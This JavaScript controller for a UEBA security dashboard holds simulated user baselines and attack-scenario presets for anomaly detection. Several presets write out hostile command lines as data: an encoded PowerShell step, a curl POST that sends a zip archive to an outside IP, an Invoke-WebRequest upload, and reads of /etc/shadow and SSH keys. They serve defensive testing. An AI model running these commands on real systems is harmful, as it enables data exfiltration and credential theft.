/**
 * UEBA Sentinel · Security Analytics Dashboard Controller (app.js)
 * Gaya visual: Modern Spacious Light SOC Theme
 * Fitur lengkap:
 *  - Pembaruan grafik in-place (chart.update('none')) dengan cache signature data
 *    agar kursor hover pada titik grafik tidak pernah merestart/memuat ulang grafik.
 *  - Sumbu X timeline memakai stempel waktu ringkas (MM-DD HH:mm · user_id).
 *  - Klik irisan grafik Severity memfilter evaluasi secara interaktif + filter chip kontekstual.
 *  - Flyout Detail Evaluasi Forensik dengan tab Ringkasan / JSON Mentah + Salin JSON + Active row highlight.
 *  - Multi-Agent Fleet 3-Tingkat (Armada -> Matriks Pengguna -> Konvergensi Baseline).
 *  - Benchmark Bab 4 lengkap (Overall 47 window, Known A/B/C, Zero-Day Scenario D) & Simulator Ambang Batas.
 *  - Tombol Uji Telegram, Toast Modern Dark & Modal konfirmasi gelap (tanpa alert/confirm browser).
 */

const API_HOST = window.location.hostname === "localhost" ? "localhost" : "127.0.0.1";
const _urlApiParam = new URLSearchParams(window.location.search).get("api");
const _cfgApiBase = (window.UEBA_CONFIG && window.UEBA_CONFIG.API_BASE ? String(window.UEBA_CONFIG.API_BASE) : "").trim();
const _storedApiBase = (localStorage.getItem("ueba_api_base") || "").trim();
const API_BASE = (_urlApiParam || _cfgApiBase || _storedApiBase || `http://${API_HOST}:8000/api/v1`).replace(/\/+$/, "");

const FEATURE_META = [
  { key: "total_events", label: "total_events", step: "1", def: 8 },
  { key: "logon_count", label: "logon_count", step: "1", def: 4 },
  { key: "privileged_logon_count", label: "privileged_logon_count", step: "1", def: 0 },
  { key: "failed_count", label: "failed_count", step: "1", def: 0 },
  { key: "off_hours_events", label: "off_hours_events", step: "1", def: 0 },
  { key: "is_weekend", label: "is_weekend (0/1)", step: "1", def: 0 },
  { key: "avg_hour", label: "avg_hour", step: "0.01", def: 9.0 },
  { key: "unique_targets", label: "unique_targets", step: "1", def: 4 },
  { key: "unique_processes", label: "unique_processes", step: "1", def: 6 },
  { key: "process_diversity", label: "process_diversity [AUTO]", step: "0.0001", def: 0.75, readonly: true },
  { key: "admin_action_count", label: "admin_action_count", step: "1", def: 1 },
  { key: "doc_action_count", label: "doc_action_count", step: "1", def: 1 },
  { key: "calc_count", label: "calc_count", step: "1", def: 0 },
  { key: "creative_count", label: "creative_count", step: "1", def: 2 },
  { key: "admin_ratio", label: "admin_ratio [AUTO]", step: "0.0001", def: 0.125, readonly: true },
  { key: "doc_ratio", label: "doc_ratio [AUTO]", step: "0.0001", def: 0.125, readonly: true },
];

const USER_BASELINES = {
  user_01: {
    user_id: "user_01",
    profile_baseline: "General_Staff",
    desc: "Pengolahan dokumen SOP/laporan (notepad.exe, msedge.exe), kalkulator (calc.exe), dan aplikasi grafis ringan (mspaint.exe).",
    ranges: "Rentang Wajar: total_events=6–14 | priv_logon=0 | failed=0 | admin_act=0–1 | doc_act=1",
    cmdline: 'notepad.exe "C:\\Users\\user_01\\Documents\\SOP_Operasional.txt" | mspaint.exe "C:\\Users\\user_01\\Pictures\\banner_draft.png" | calc.exe',
    rules: ["60118 (Logon Success 4624)", "92004 (Sysmon Process Spawn)"],
    features: {
      total_events: 6, logon_count: 3, privileged_logon_count: 0, failed_count: 0,
      off_hours_events: 0, is_weekend: 0, avg_hour: 15.0, unique_targets: 3,
      unique_processes: 5, process_diversity: 0.8333, admin_action_count: 1,
      doc_action_count: 1, calc_count: 1, creative_count: 0, admin_ratio: 0.1667, doc_ratio: 0.1667
    }
  },
  user_02: {
    user_id: "user_02",
    profile_baseline: "General_Staff",
    desc: "Aktivitas administrasi dokumen (.xlsx, .pdf, .txt), kalkulasi finansial (calc.exe), dan akses portal internal (msedge.exe).",
    ranges: "Rentang Wajar: total_events=7–15 | priv_logon=0 | failed=0 | admin_act=0–1 | doc_act=1",
    cmdline: 'notepad.exe "C:\\Users\\user_02\\Documents\\Laporan_Bulanan.txt" | calc.exe | msedge.exe https://intranet.corp.local/portal',
    rules: ["60118 (Logon Success 4624)", "92004 (Sysmon Process Spawn)"],
    features: {
      total_events: 8, logon_count: 4, privileged_logon_count: 0, failed_count: 0,
      off_hours_events: 0, is_weekend: 0, avg_hour: 9.0, unique_targets: 4,
      unique_processes: 6, process_diversity: 0.75, admin_action_count: 1,
      doc_action_count: 1, calc_count: 0, creative_count: 2, admin_ratio: 0.125, doc_ratio: 0.125
    }
  },
  user_03: {
    user_id: "user_03",
    profile_baseline: "Privileged_Staff",
    desc: "Akun IT Administrator yang sah melakukan login hak istimewa (EID 4672) serta menjalankan utilitas diagnostik (tasklist.exe, ping.exe, mmc.exe).",
    ranges: "Rentang Wajar: total_events=8–18 | priv_logon=1–4 | failed=0 | admin_act=1–3 (median=2)",
    cmdline: "tasklist.exe /svc | ping.exe -n 4 192.168.10.1 | mmc.exe compmgmt.msc",
    rules: ["60107 (Special Privileges Assigned 4672)", "92004 (Sysmon Process Spawn)"],
    features: {
      total_events: 13, logon_count: 4, privileged_logon_count: 4, failed_count: 0,
      off_hours_events: 0, is_weekend: 0, avg_hour: 11.0, unique_targets: 4,
      unique_processes: 6, process_diversity: 0.4615, admin_action_count: 2,
      doc_action_count: 1, calc_count: 1, creative_count: 0, admin_ratio: 0.1538, doc_ratio: 0.0769
    }
  },
  user_04: {
    user_id: "user_04",
    profile_baseline: "General_Staff",
    desc: "Aktivitas lintas aplikasi perkantoran (dokumen, kalkulator, desain visual, peramban web) dengan pola volume sedang.",
    ranges: "Rentang Wajar: total_events=6–13 | priv_logon=0 | failed=0 | admin_act=0–1 | doc_act=1",
    cmdline: 'notepad.exe "C:\\Users\\user_04\\Documents\\Rekap_Harian.txt" | calc.exe | mspaint.exe',
    rules: ["60118 (Logon Success 4624)", "92004 (Sysmon Process Spawn)"],
    features: {
      total_events: 11, logon_count: 4, privileged_logon_count: 0, failed_count: 0,
      off_hours_events: 0, is_weekend: 0, avg_hour: 9.0, unique_targets: 5,
      unique_processes: 7, process_diversity: 0.6364, admin_action_count: 1,
      doc_action_count: 1, calc_count: 1, creative_count: 0, admin_ratio: 0.0909, doc_ratio: 0.0909
    }
  },
  user_05: {
    user_id: "user_05",
    profile_baseline: "General_Staff",
    desc: "Aktivitas rutin perkantoran lintas aplikasi (pengeditan teks, penelusuran web internal, aplikasi grafis) tanpa akses perintah sistem.",
    ranges: "Rentang Wajar: total_events=5–12 | priv_logon=0 | failed=0 | admin_act=0–1 | doc_act=1",
    cmdline: 'notepad.exe "C:\\Users\\user_05\\Documents\\Catatan_Rapat.txt" | msedge.exe https://intranet.corp.local',
    rules: ["60118 (Logon Success 4624)", "92004 (Sysmon Process Spawn)"],
    features: {
      total_events: 11, logon_count: 4, privileged_logon_count: 0, failed_count: 0,
      off_hours_events: 0, is_weekend: 0, avg_hour: 9.0, unique_targets: 4,
      unique_processes: 6, process_diversity: 0.5455, admin_action_count: 1,
      doc_action_count: 1, calc_count: 0, creative_count: 1, admin_ratio: 0.0909, doc_ratio: 0.0909
    }
  }
};

const PRESETS = {
  normal: USER_BASELINES.user_02,
  normal_priv: USER_BASELINES.user_03,
  benign_drift: {
    user_id: "user_03",
    profile_baseline: "Privileged_Staff",
    cmdline: 'calc.exe | mspaint.exe "C:\\Users\\user_03\\Pictures\\topologi_jaringan.png" | tasklist.exe /svc',
    rules: ["60107 (Special Privileges Assigned 4672)", "92004 (Sysmon Process Spawn)"],
    features: {
      total_events: 18, logon_count: 2, privileged_logon_count: 2, failed_count: 0,
      off_hours_events: 0, is_weekend: 0, avg_hour: 14.0, unique_targets: 4,
      unique_processes: 5, process_diversity: 0.2778, admin_action_count: 2,
      doc_action_count: 2, calc_count: 5, creative_count: 5, admin_ratio: 0.1111, doc_ratio: 0.1111
    }
  },
  scen_a: {
    user_id: "user_01",
    profile_baseline: "General_Staff",
    cmdline: 'cmd.exe /c whoami /all & net localgroup administrators | powershell.exe -NoP -Command "Get-Acl C:\\Shares\\Restricted | Format-List"',
    rules: ["67027 (Process Created 4688)", "92036 (Discovery Command)"],
    features: {
      total_events: 21, logon_count: 2, privileged_logon_count: 1, failed_count: 0,
      off_hours_events: 21, is_weekend: 0, avg_hour: 22.15, unique_targets: 4,
      unique_processes: 8, process_diversity: 0.381, admin_action_count: 6,
      doc_action_count: 0, calc_count: 0, creative_count: 0, admin_ratio: 0.2857, doc_ratio: 0.0
    }
  },
  scen_b: {
    user_id: "user_02",
    profile_baseline: "General_Staff",
    cmdline: "Audit Object Access Denied (EID 4663) on C:\\Restricted\\Gaji_2026.xlsx | tar.exe -a -cf C:\\Temp\\staging_docs.zip C:\\Users\\user_02\\Documents\\*.pdf",
    rules: ["60109 (Object Access Denied)", "92039 (Archive Staging Activity)"],
    features: {
      total_events: 26, logon_count: 2, privileged_logon_count: 1, failed_count: 3,
      off_hours_events: 26, is_weekend: 1, avg_hour: 14.5, unique_targets: 5,
      unique_processes: 7, process_diversity: 0.2692, admin_action_count: 4,
      doc_action_count: 8, calc_count: 0, creative_count: 0, admin_ratio: 0.1538, doc_ratio: 0.3077
    }
  },
  scen_c: {
    user_id: "user_04",
    profile_baseline: "General_Staff",
    cmdline: "Failed Logon 4625 (x15) -> net.exe use \\\\WIN-SIM-VM01\\IPC$ | powershell.exe -enc UwB0AGEAcgB0AC0AUwBsAGUAZQBwACAALQBzACAANQA=",
    rules: ["60122 (Logon Failure 4625)", "92032 (Encoded PowerShell)"],
    features: {
      total_events: 34, logon_count: 2, privileged_logon_count: 1, failed_count: 15,
      off_hours_events: 34, is_weekend: 0, avg_hour: 2.3, unique_targets: 6,
      unique_processes: 9, process_diversity: 0.2647, admin_action_count: 7,
      doc_action_count: 1, calc_count: 0, creative_count: 0, admin_ratio: 0.2059, doc_ratio: 0.0294
    }
  },
  scen_d: {
    user_id: "user_05",
    profile_baseline: "General_Staff",
    cmdline: "schtasks.exe /query /fo LIST /v | certutil.exe -encode C:\\Temp\\rekap.csv C:\\Temp\\rekap.b64 | powershell.exe Invoke-WebRequest -Uri http://198.51.100.42:8080/upload -Method POST",
    rules: ["92036 (Scheduled Task Recon)", "92041 (Suspicious Outbound HTTP)"],
    features: {
      total_events: 29, logon_count: 2, privileged_logon_count: 1, failed_count: 0,
      off_hours_events: 29, is_weekend: 0, avg_hour: 23.4, unique_targets: 5,
      unique_processes: 10, process_diversity: 0.3448, admin_action_count: 9,
      doc_action_count: 3, calc_count: 0, creative_count: 0, admin_ratio: 0.3103, doc_ratio: 0.1034
    }
  }
};

const WINDOWS_V3_18F_META = [
  { key: "total_events", label: "total_events", step: "1", def: 12 },
  { key: "logon_count", label: "logon_count", step: "1", def: 2 },
  { key: "privileged_logon_count", label: "privileged_logon_count", step: "1", def: 0 },
  { key: "failed_logon_count", label: "failed_logon_count (4625)", step: "1", def: 0 },
  { key: "off_hours_events", label: "off_hours_events", step: "1", def: 0 },
  { key: "is_weekend", label: "is_weekend (0/1)", step: "1", def: 0 },
  { key: "avg_hour", label: "avg_hour", step: "0.01", def: 10.5 },
  { key: "unique_processes", label: "unique_processes", step: "1", def: 5 },
  { key: "process_diversity", label: "process_diversity [AUTO]", step: "0.0001", def: 0.4167, readonly: true },
  { key: "unique_targets", label: "unique_targets", step: "1", def: 2 },
  { key: "recon_or_admin_cmd_count", label: "recon_or_admin_cmd_count", step: "1", def: 0 },
  { key: "object_access_denied_count", label: "object_access_denied_count", step: "1", def: 0 },
  { key: "archive_or_nonbrowser_net_count", label: "archive_or_nonbrowser_net_count", step: "1", def: 0 },
  { key: "admin_cmd_ratio", label: "admin_cmd_ratio [AUTO]", step: "0.0001", def: 0.0, readonly: true },
  { key: "remote_or_explicit_logon_count", label: "remote_or_explicit_logon_count", step: "1", def: 0 },
  { key: "persistence_or_account_mod_count", label: "persistence_or_account_mod_count", step: "1", def: 0 },
  { key: "encoded_or_lolbin_count", label: "encoded_or_lolbin_count", step: "1", def: 0 },
  { key: "unseen_process_count", label: "unseen_process_count", step: "1", def: 0 },
];

const LINUX_18F_META = [
  { key: "total_events", label: "total_events", step: "1", def: 10 },
  { key: "ssh_logon_count", label: "ssh_logon_count", step: "1", def: 1 },
  { key: "sudo_exec_count", label: "sudo_exec_count", step: "1", def: 0 },
  { key: "failed_auth_count", label: "failed_auth_count", step: "1", def: 0 },
  { key: "off_hours_events", label: "off_hours_events", step: "1", def: 0 },
  { key: "is_weekend", label: "is_weekend (0/1)", step: "1", def: 0 },
  { key: "avg_hour", label: "avg_hour", step: "0.01", def: 10.5 },
  { key: "unique_commands", label: "unique_commands", step: "1", def: 4 },
  { key: "command_diversity", label: "command_diversity [AUTO]", step: "0.0001", def: 0.4, readonly: true },
  { key: "unique_targets", label: "unique_targets", step: "1", def: 2 },
  { key: "shell_recon_count", label: "shell_recon_count", step: "1", def: 0 },
  { key: "sensitive_file_access_count", label: "sensitive_file_access_count", step: "1", def: 0 },
  { key: "archive_transfer_count", label: "archive_transfer_count", step: "1", def: 0 },
  { key: "admin_cmd_ratio", label: "admin_cmd_ratio [AUTO]", step: "0.0001", def: 0.0, readonly: true },
  { key: "unseen_source_ip_count", label: "unseen_source_ip_count", step: "1", def: 0 },
  { key: "persistence_or_account_mod_count", label: "persistence_or_account_mod_count", step: "1", def: 0 },
  { key: "exec_from_temp_or_obfuscated_count", label: "exec_from_temp_or_obfuscated_count", step: "1", def: 0 },
  { key: "unseen_command_count", label: "unseen_command_count", step: "1", def: 0 },
];

const WIN_V3_BASELINES = {
  sim_win_u01: {
    user_id: "sim_win_u01",
    profile_baseline: "General_Staff",
    label: "sim_win_u01 · General_Staff (Opsi A soffice + findstr)",
    desc: "Simulasi sandbox Opsi W-1 (18F) akun staf umum: konversi Excel -> PDF (soffice.com), cek portal internal (msedge.exe --dump-dom), & verifikasi catatan.",
    ranges: "Rentang Wajar 18F: total=8–18 | failed_logon=0 | obj_denied=0 | archive=0 | lolbin=0 | persist=0",
    cmdline: '"C:\\Program Files\\LibreOffice\\program\\soffice.com" --headless --convert-to pdf C:\\UEBA-Lab\\Personal\\user_01\\reconciled_user_01.xlsx | "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe" --headless --dump-dom http://127.0.0.1:8085/portal | findstr.exe VERIFIED C:\\UEBA-Lab\\Personal\\user_01\\work_notes.txt',
    rules: ["60118", "67027"],
    features: {
      total_events: 12, logon_count: 1, privileged_logon_count: 0, failed_logon_count: 0,
      off_hours_events: 0, is_weekend: 0, avg_hour: 10.25, unique_processes: 5,
      process_diversity: 0.4167, unique_targets: 2, recon_or_admin_cmd_count: 0,
      object_access_denied_count: 0, archive_or_nonbrowser_net_count: 0, admin_cmd_ratio: 0.0,
      remote_or_explicit_logon_count: 0, persistence_or_account_mod_count: 0,
      encoded_or_lolbin_count: 0, unseen_process_count: 0
    }
  },
  sim_win_u02: {
    user_id: "sim_win_u02",
    profile_baseline: "General_Staff",
    label: "sim_win_u02 · General_Staff (Laporan & Edge Portal)",
    desc: "Simulasi sandbox 18F staf administrasi: rekonsiliasi CSV (sort.exe), perbandingan baseline (fc.exe), dan rendering portal lokal.",
    ranges: "Rentang Wajar 18F: total=8–16 | failed_logon=0 | obj_denied=0 | remote_explicit=0 | lolbin=0",
    cmdline: 'sort.exe C:\\UEBA-Lab\\Personal\\user_02\\work_metrics.csv /O C:\\UEBA-Lab\\Personal\\user_02\\sorted_user_02.csv | fc.exe C:\\UEBA-Lab\\Personal\\user_02\\work_notes.txt C:\\UEBA-Lab\\Personal\\user_02\\baseline_ref.txt | "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe" --headless --dump-dom http://127.0.0.1:8085/portal',
    rules: ["60118", "67027"],
    features: {
      total_events: 11, logon_count: 1, privileged_logon_count: 0, failed_logon_count: 0,
      off_hours_events: 0, is_weekend: 0, avg_hour: 11.1, unique_processes: 5,
      process_diversity: 0.4545, unique_targets: 2, recon_or_admin_cmd_count: 0,
      object_access_denied_count: 0, archive_or_nonbrowser_net_count: 0, admin_cmd_ratio: 0.0,
      remote_or_explicit_logon_count: 0, persistence_or_account_mod_count: 0,
      encoded_or_lolbin_count: 0, unseen_process_count: 0
    }
  },
  sim_win_u03: {
    user_id: "sim_win_u03",
    profile_baseline: "Privileged_Staff",
    label: "sim_win_u03 · Privileged_Staff (IT Admin & Maintenance)",
    desc: "Simulasi sandbox 18F akun admin Windows (Privileged_Staff) dengan toleransi profile-aware pada priv_ops_audit.ps1 & pemeriksaan layanan WazuhSvc.",
    ranges: "Rentang Wajar Admin 18F: total=12–24 | priv_logon=1–4 | recon_admin<=8 | ratio<=0.40 | MITRE=0",
    cmdline: 'powershell.exe -NoProfile -File C:\\UEBA-Lab\\Scripts\\priv_ops_audit.ps1 | sc.exe query WazuhSvc | robocopy.exe C:\\UEBA-Lab\\Shared\\Reports C:\\UEBA-Lab\\Shared\\Staging /L',
    rules: ["60107", "67027"],
    features: {
      total_events: 22, logon_count: 2, privileged_logon_count: 2, failed_logon_count: 0,
      off_hours_events: 22, is_weekend: 0, avg_hour: 18.66, unique_processes: 8,
      process_diversity: 0.3636, unique_targets: 3, recon_or_admin_cmd_count: 5,
      object_access_denied_count: 0, archive_or_nonbrowser_net_count: 0, admin_cmd_ratio: 0.2273,
      remote_or_explicit_logon_count: 0, persistence_or_account_mod_count: 0,
      encoded_or_lolbin_count: 0, unseen_process_count: 0
    }
  },
  sim_win_u04: {
    user_id: "sim_win_u04",
    profile_baseline: "General_Staff",
    label: "sim_win_u04 · General_Staff (Multi-App & Lembur)",
    desc: "Simulasi sandbox 18F akun staf umum untuk pengujian jam lembur wajar (C-Benign) tanpa indikator High-Impact.",
    ranges: "Rentang Wajar 18F: total=7–16 | off_hours boleh saat lembur bila High-Impact=0 & MITRE=0",
    cmdline: 'findstr.exe VERIFIED C:\\UEBA-Lab\\Personal\\user_04\\work_notes.txt | ping.exe -n 2 127.0.0.1 | sort.exe C:\\UEBA-Lab\\Personal\\user_04\\work_metrics.csv /O C:\\UEBA-Lab\\Personal\\user_04\\sorted_user_04.csv',
    rules: ["60118", "67027"],
    features: {
      total_events: 10, logon_count: 1, privileged_logon_count: 0, failed_logon_count: 0,
      off_hours_events: 0, is_weekend: 0, avg_hour: 14.2, unique_processes: 4,
      process_diversity: 0.4, unique_targets: 2, recon_or_admin_cmd_count: 0,
      object_access_denied_count: 0, archive_or_nonbrowser_net_count: 0, admin_cmd_ratio: 0.0,
      remote_or_explicit_logon_count: 0, persistence_or_account_mod_count: 0,
      encoded_or_lolbin_count: 0, unseen_process_count: 0
    }
  },
  sim_win_u05: {
    user_id: "sim_win_u05",
    profile_baseline: "General_Staff",
    label: "sim_win_u05 · General_Staff (Dokumen & Portal)",
    desc: "Simulasi sandbox 18F akun staf umum untuk uji skenario normal maupun Zero-Day Skenario D.",
    ranges: "Rentang Wajar 18F: total=7–15 | lolbin=0 | persist=0 | archive=0",
    cmdline: '"C:\\Program Files\\LibreOffice\\program\\soffice.com" --headless --convert-to pdf C:\\UEBA-Lab\\Personal\\user_05\\draft_user_05.docx | findstr.exe VERIFIED C:\\UEBA-Lab\\Personal\\user_05\\work_notes.txt',
    rules: ["60118", "67027"],
    features: {
      total_events: 9, logon_count: 1, privileged_logon_count: 0, failed_logon_count: 0,
      off_hours_events: 0, is_weekend: 0, avg_hour: 15.1, unique_processes: 4,
      process_diversity: 0.4444, unique_targets: 2, recon_or_admin_cmd_count: 0,
      object_access_denied_count: 0, archive_or_nonbrowser_net_count: 0, admin_cmd_ratio: 0.0,
      remote_or_explicit_logon_count: 0, persistence_or_account_mod_count: 0,
      encoded_or_lolbin_count: 0, unseen_process_count: 0
    }
  }
};

const WIN_V3_PRESETS = {
  normal: WIN_V3_BASELINES.sim_win_u02,
  normal_priv: WIN_V3_BASELINES.sim_win_u03,
  benign_drift: {
    user_id: "sim_win_u04",
    profile_baseline: "General_Staff",
    cmdline: 'findstr.exe VERIFIED C:\\UEBA-Lab\\Personal\\user_04\\work_notes.txt | "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe" --headless --dump-dom http://127.0.0.1:8085/portal | sort.exe C:\\UEBA-Lab\\Personal\\user_04\\work_metrics.csv /O C:\\UEBA-Lab\\Personal\\user_04\\sorted_user_04.csv',
    rules: ["60118", "67027"],
    features: {
      total_events: 14, logon_count: 1, privileged_logon_count: 0, failed_logon_count: 0,
      off_hours_events: 14, is_weekend: 0, avg_hour: 19.25, unique_processes: 5,
      process_diversity: 0.3571, unique_targets: 2, recon_or_admin_cmd_count: 0,
      object_access_denied_count: 0, archive_or_nonbrowser_net_count: 0, admin_cmd_ratio: 0.0,
      remote_or_explicit_logon_count: 0, persistence_or_account_mod_count: 0,
      encoded_or_lolbin_count: 0, unseen_process_count: 0
    }
  },
  scen_a: {
    user_id: "sim_win_u01",
    profile_baseline: "General_Staff",
    cmdline: 'whoami /all | net localgroup administrators | net user | systeminfo | Get-Acl C:\\UEBA-Lab\\Restricted',
    rules: ["67027", "92036"],
    features: {
      total_events: 19, logon_count: 1, privileged_logon_count: 0, failed_logon_count: 0,
      off_hours_events: 0, is_weekend: 0, avg_hour: 13.4, unique_processes: 8,
      process_diversity: 0.4211, unique_targets: 4, recon_or_admin_cmd_count: 5,
      object_access_denied_count: 0, archive_or_nonbrowser_net_count: 0, admin_cmd_ratio: 0.2632,
      remote_or_explicit_logon_count: 0, persistence_or_account_mod_count: 0,
      encoded_or_lolbin_count: 0, unseen_process_count: 3
    }
  },
  scen_b: {
    user_id: "sim_win_u02",
    profile_baseline: "General_Staff",
    cmdline: "EID 4663 Object Access Denied C:\\UEBA-Lab\\Restricted\\payroll_records.csv | tar.exe -a -cf C:\\Temp\\report_archive_q4.zip C:\\UEBA-Lab\\Shared\\Reports",
    rules: ["60109", "92039"],
    features: {
      total_events: 21, logon_count: 1, privileged_logon_count: 0, failed_logon_count: 0,
      off_hours_events: 0, is_weekend: 0, avg_hour: 14.5, unique_processes: 7,
      process_diversity: 0.3333, unique_targets: 4, recon_or_admin_cmd_count: 2,
      object_access_denied_count: 2, archive_or_nonbrowser_net_count: 1, admin_cmd_ratio: 0.0952,
      remote_or_explicit_logon_count: 0, persistence_or_account_mod_count: 0,
      encoded_or_lolbin_count: 0, unseen_process_count: 2
    }
  },
  scen_c: {
    user_id: "sim_win_u04",
    profile_baseline: "General_Staff",
    cmdline: "EID 4625 Failed Logon from 100.64.0.99 | EID 4624 LogonType=3 IP=100.64.0.99 | whoami /all | net user | net use \\\\100.64.0.10\\IPC$",
    rules: ["60122", "60204"],
    features: {
      total_events: 24, logon_count: 1, privileged_logon_count: 0, failed_logon_count: 5,
      off_hours_events: 24, is_weekend: 0, avg_hour: 1.5, unique_processes: 7,
      process_diversity: 0.2917, unique_targets: 4, recon_or_admin_cmd_count: 3,
      object_access_denied_count: 0, archive_or_nonbrowser_net_count: 0, admin_cmd_ratio: 0.125,
      remote_or_explicit_logon_count: 1, persistence_or_account_mod_count: 0,
      encoded_or_lolbin_count: 0, unseen_process_count: 2
    }
  },
  scen_d: {
    user_id: "sim_win_u05",
    profile_baseline: "General_Staff",
    cmdline: 'powershell.exe -NoProfile -EncodedCommand RwBlAHQALQBEAGEAdABlAA== | tar.exe -a -cf C:\\Temp\\report_archive_q4.zip C:\\UEBA-Lab\\Personal\\user_05 | certutil.exe -f -encode C:\\Temp\\report_archive_q4.zip C:\\Temp\\sync_cache.b64 | schtasks.exe /create /tn SystemDiagSync /tr "cmd.exe /c exit 0" /sc DAILY /st 23:59 /f | curl.exe -s -X POST --data-binary @C:\\Temp\\report_archive_q4.zip http://100.64.0.99:8888/sync',
    rules: ["60140", "92032", "92039", "92041"],
    features: {
      total_events: 28, logon_count: 1, privileged_logon_count: 0, failed_logon_count: 0,
      off_hours_events: 28, is_weekend: 0, avg_hour: 23.2, unique_processes: 10,
      process_diversity: 0.3571, unique_targets: 6, recon_or_admin_cmd_count: 2,
      object_access_denied_count: 0, archive_or_nonbrowser_net_count: 2, admin_cmd_ratio: 0.0714,
      remote_or_explicit_logon_count: 0, persistence_or_account_mod_count: 2,
      encoded_or_lolbin_count: 2, unseen_process_count: 4
    }
  }
};

const LINUX_18F_BASELINES = {
  sim_lin_u01: {
    user_id: "sim_lin_u01",
    profile_baseline: "Linux_Standard_User",
    label: "sim_lin_u01 · Linux_Standard_User (Developer Git & Unittest)",
    desc: "Simulasi sandbox Linux 18F akun developer standar: siklus Git, python3 -m unittest, dan pembacaan log aplikasi tanpa sudo.",
    ranges: "Rentang Wajar Linux 18F: total=6–15 | sudo=0 | failed_auth=0 | temp_exec=0 | persist=0",
    cmdline: "git status | python3 -m unittest discover -s tests | ls -la /home/lin_user01",
    rules: ["80700", "5715"],
    features: {
      total_events: 10, ssh_logon_count: 1, sudo_exec_count: 0, failed_auth_count: 0,
      off_hours_events: 0, is_weekend: 0, avg_hour: 10.5, unique_commands: 4,
      command_diversity: 0.4, unique_targets: 2, shell_recon_count: 0,
      sensitive_file_access_count: 0, archive_transfer_count: 0, admin_cmd_ratio: 0.0,
      unseen_source_ip_count: 0, persistence_or_account_mod_count: 0,
      exec_from_temp_or_obfuscated_count: 0, unseen_command_count: 0
    }
  },
  sim_lin_u02: {
    user_id: "sim_lin_u02",
    profile_baseline: "Linux_Sudoer_Admin",
    label: "sim_lin_u02 · Linux_Sudoer_Admin (SysAdmin & Maintenance)",
    desc: "Simulasi sandbox Linux 18F akun sudoer sah (Linux_Sudoer_Admin) saat maintenance: sudo systemctl status, journalctl, dan cek ruang disk.",
    ranges: "Rentang Wajar Admin 18F: total=10–24 | sudo<=6 | recon<=8 | ratio<=0.40 | MITRE=0",
    cmdline: "sudo systemctl status ssh | sudo journalctl -n 20 --no-pager | df -h",
    rules: ["5402", "80700"],
    features: {
      total_events: 18, ssh_logon_count: 1, sudo_exec_count: 4, failed_auth_count: 0,
      off_hours_events: 18, is_weekend: 0, avg_hour: 20.1, unique_commands: 6,
      command_diversity: 0.3333, unique_targets: 3, shell_recon_count: 2,
      sensitive_file_access_count: 0, archive_transfer_count: 0, admin_cmd_ratio: 0.3333,
      unseen_source_ip_count: 0, persistence_or_account_mod_count: 0,
      exec_from_temp_or_obfuscated_count: 0, unseen_command_count: 0
    }
  },
  sim_lin_u03: {
    user_id: "sim_lin_u03",
    profile_baseline: "Linux_Standard_User",
    label: "sim_lin_u03 · Linux_Standard_User (Ops Health & Checksum)",
    desc: "Simulasi sandbox Linux 18F akun operator standar: curl -I localhost, sha256sum arsip aplikasi, dan sinkronisasi lokal.",
    ranges: "Rentang Wajar Linux 18F: total=6–14 | sudo=0 | archive=0 | temp_exec=0",
    cmdline: "curl -s -I http://127.0.0.1:8000/api/health | sha256sum /home/lin_user03/app/artifact.tar.gz",
    rules: ["80700"],
    features: {
      total_events: 9, ssh_logon_count: 1, sudo_exec_count: 0, failed_auth_count: 0,
      off_hours_events: 0, is_weekend: 0, avg_hour: 14.3, unique_commands: 4,
      command_diversity: 0.4444, unique_targets: 2, shell_recon_count: 0,
      sensitive_file_access_count: 0, archive_transfer_count: 0, admin_cmd_ratio: 0.0,
      unseen_source_ip_count: 0, persistence_or_account_mod_count: 0,
      exec_from_temp_or_obfuscated_count: 0, unseen_command_count: 0
    }
  }
};

const LINUX_18F_PRESETS = {
  normal: LINUX_18F_BASELINES.sim_lin_u01,
  normal_priv: LINUX_18F_BASELINES.sim_lin_u02,
  benign_drift: {
    user_id: "sim_lin_u01",
    profile_baseline: "Linux_Standard_User",
    cmdline: "git status | python3 --version | ls -la /home/lin_user01",
    rules: ["5715", "80700"],
    features: {
      total_events: 9, ssh_logon_count: 1, sudo_exec_count: 0, failed_auth_count: 0,
      off_hours_events: 9, is_weekend: 0, avg_hour: 1.0, unique_commands: 4,
      command_diversity: 0.4444, unique_targets: 1, shell_recon_count: 0,
      sensitive_file_access_count: 0, archive_transfer_count: 0, admin_cmd_ratio: 0.0,
      unseen_source_ip_count: 0, persistence_or_account_mod_count: 0,
      exec_from_temp_or_obfuscated_count: 0, unseen_command_count: 0
    }
  },
  scen_a: {
    user_id: "sim_lin_u01",
    profile_baseline: "Linux_Standard_User",
    cmdline: "sudo -n -l | sudo -n cat /etc/shadow | id -a | cat /etc/passwd | ss -tulpn | find / -perm -4000",
    rules: ["5401", "80710"],
    features: {
      total_events: 16, ssh_logon_count: 1, sudo_exec_count: 0, failed_auth_count: 2,
      off_hours_events: 0, is_weekend: 0, avg_hour: 11.4, unique_commands: 7,
      command_diversity: 0.4375, unique_targets: 4, shell_recon_count: 4,
      sensitive_file_access_count: 0, archive_transfer_count: 0, admin_cmd_ratio: 0.25,
      unseen_source_ip_count: 0, persistence_or_account_mod_count: 0,
      exec_from_temp_or_obfuscated_count: 0, unseen_command_count: 4
    }
  },
  scen_b: {
    user_id: "sim_lin_u02",
    profile_baseline: "Linux_Sudoer_Admin",
    cmdline: "sudo cat /etc/shadow | sudo cat /etc/sudoers | sudo cat /home/lin_user01/.ssh/authorized_keys | tar -czf /tmp/.cache_sync.tar.gz /etc/passwd /etc/hosts",
    rules: ["5402", "80720"],
    features: {
      total_events: 18, ssh_logon_count: 1, sudo_exec_count: 3, failed_auth_count: 0,
      off_hours_events: 0, is_weekend: 0, avg_hour: 15.2, unique_commands: 6,
      command_diversity: 0.3333, unique_targets: 4, shell_recon_count: 1,
      sensitive_file_access_count: 3, archive_transfer_count: 1, admin_cmd_ratio: 0.2222,
      unseen_source_ip_count: 0, persistence_or_account_mod_count: 0,
      exec_from_temp_or_obfuscated_count: 0, unseen_command_count: 2
    }
  },
  scen_c: {
    user_id: "sim_lin_u01",
    profile_baseline: "Linux_Standard_User",
    cmdline: "Failed password for lin_user01 from 100.64.0.99 | Accepted password for lin_user01 from 100.64.0.99 | id -a | cat /etc/passwd | ss -tulpn",
    rules: ["5760", "5715"],
